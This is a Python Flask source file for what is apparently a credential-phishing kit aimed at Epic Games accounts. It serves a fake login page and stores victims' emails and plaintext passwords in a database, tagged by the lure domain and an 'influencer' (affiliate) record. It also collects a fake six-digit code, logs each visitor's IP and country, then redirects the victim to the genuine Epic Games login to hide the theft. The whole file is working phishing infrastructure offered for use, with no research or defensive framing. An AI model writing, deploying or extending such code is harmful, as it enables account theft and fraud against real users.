import os
import logging
import re
import threading
import queue
import asyncio
import atexit
import requests
import time
import asyncpg
from flask import Flask, render_template, request, jsonify, session, url_for, redirect, abort, g
from flask_session import Session
from bs4 import BeautifulSoup
import redis
import json
import geoip2.database
from flask_limiter import Limiter
from flask_limiter.util import get_remote_address
import dns.resolver

# Configure logging
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s'
)
logger = logging.getLogger(__name__)

app = Flask(__name__)
app.config['UPLOAD_FOLDER'] = 'static'
app.secret_key = 'a_very_strong_secret_key_1234567890!@#$%^&*()'
app.config["SESSION_PERMANENT"] = False
app.config['SESSION_TYPE'] = 'filesystem'
Session(app)

# Initialize rate limiter
limiter = Limiter(
    app=app,
    key_func=get_remote_address,
    default_limits=["200 per day", "50 per hour"]
)

# Database configuration
DB_CONFIG = {
    "user": "postgres",
    "password": "password",
    "database": "database",
    "host": "localhost",
    "port": 5432
}

# Redis configuration
REDIS_CONFIG = {
    "host": "localhost",
    "port": 6379,
    "db": 0
}

redis_client = redis.Redis(**REDIS_CONFIG)
db_pool = None


@app.before_request
async def check_domain():
    """Check domain and set context before each request"""
    domain = request.headers.get('Host')
    if domain:
        domain = domain.split(':')[0]  # Remove port if present
        domain_info = await get_domain_info(domain)

        if domain_info and domain_info['is_active']:
            g.domain_id = domain_info['id']
            g.influencer_id = domain_info['influencer_id']
            g.domain_name = domain_info['name']

            # Log visit
            ip_address = request.remote_addr
            country_code = get_ip_country(ip_address)
            await log_visit(domain_info['id'], ip_address, country_code)
        else:
            abort(404)


@app.route('/')
async def main_page():
    """Render login page"""
    return render_template('auth/login.html')


@app.route('/submit', methods=['POST'])
@limiter.limit("5/minute")
async def submit():
    """Handle login form submission"""
    try:
        email = request.form.get('email')
        password = request.form.get('password')

        if not email or not password:
            return jsonify({'error': 'Missing required fields'}), 400

        # Store credentials in session for verification
        session['email'] = email
        session['password'] = password
        session['correlation_id'] = generate_correlation_id()

        # Send verification email (mock)
        send_verification_email(email)

        return redirect(url_for('verify_page'))
    except Exception as e:
        logger.error(f"Login error: {str(e)}")
        return jsonify({'error': 'Login failed'}), 500


@app.route('/verify')
async def verify_page():
    """Render verification page"""
    email = session.get('email')
    if not email:
        return redirect(url_for('main_page'))

    return render_template('auth/verify.html',
                           email=email,
                           correlation_id=session.get('correlation_id'))


@app.route('/verify', methods=['POST'])
@limiter.limit("5/minute")
async def verify():
    """Handle verification code submission"""
    try:
        # Get verification code from form
        code = ''.join(
            [request.form.get(f'digit{i}', '') for i in range(1, 7)])

        if not code or len(code) != 6:
            return render_template('auth/verify.html',
                                   email=session.get('email'),
                                   error='Invalid verification code',
                                   correlation_id=session.get('correlation_id'))

        # Get stored credentials
        email = session.get('email')
        password = session.get('password')

        if not email or not password:
            return redirect(url_for('main_page'))

        # Save account
        await save_account_to_db(email, password, g.domain_name)

        # Clear session
        session.clear()

        return redirect('https://www.epicgames.com/id/login')
    except Exception as e:
        logger.error(f"Verification error: {str(e)}")
        return render_template('auth/verify.html',
                               email=session.get('email'),
                               error='Verification failed',
                               correlation_id=session.get('correlation_id'))


def generate_correlation_id():
    """Generate a unique correlation ID"""
    import uuid
    return str(uuid.uuid1())


def send_verification_email(email):
    """Mock function to simulate sending verification email"""
    logger.info(f"Verification email sent to {email}")


async def get_domain_info(domain_name):
    """Get domain information from database"""
    async with db_pool.acquire() as conn:
        query = """
            SELECT d.id, d.name, d.status, d.is_active, i.id as influencer_id, i.telegram_id
            FROM domains d
            LEFT JOIN influencers i ON d.influencer_id = i.id
            WHERE d.name = $1
        """
        return await conn.fetchrow(query, domain_name)


def get_ip_country(ip_address):
    """Get country information for IP address"""
    try:
        response = requests.get(f"https://ipwhois.app/json/{ip_address}")
        response.raise_for_status()
        data = response.json()

        if data.get("success") is True:
            country_name = data.get("country", "Unknown")
            country_code = data.get("country_code", "")
            emoji = ''.join(chr(127397 + ord(char))
                            for char in country_code.upper())
            return f"{country_name} {emoji}"
    except Exception as e:
        logger.error(f"Error getting IP country: {str(e)}")

    return "Unknown"


async def log_visit(domain_id, ip_address, country_code):
    """Log domain visit to database"""
    async with db_pool.acquire() as conn:
        query = """
            INSERT INTO domain_visits (domain_id, ip_address, country_code)
            VALUES ($1, $2, $3)
        """
        await conn.execute(query, domain_id, ip_address, country_code)


async def save_account_to_db(email, password, domain_name):
    """Save account credentials to database"""
    async with db_pool.acquire() as conn:
        query = """
            INSERT INTO accounts (email, password, domain_name)
            VALUES ($1, $2, $3)
            ON CONFLICT DO NOTHING
        """
        await conn.execute(query, email, password, domain_name)


async def init_app():
    """Initialize the application"""
    global db_pool
    try:
        # Create database pool
        db_pool = await asyncpg.create_pool(**DB_CONFIG)
        logger.info("Database pool created successfully")
    except Exception as e:
        logger.error(f"Error initializing app: {str(e)}")
        raise e

if __name__ == "__main__":
    # Initialize the app
    asyncio.run(init_app())

    # Run the Flask app
    app.run(host='0.0.0.0', port=5000)
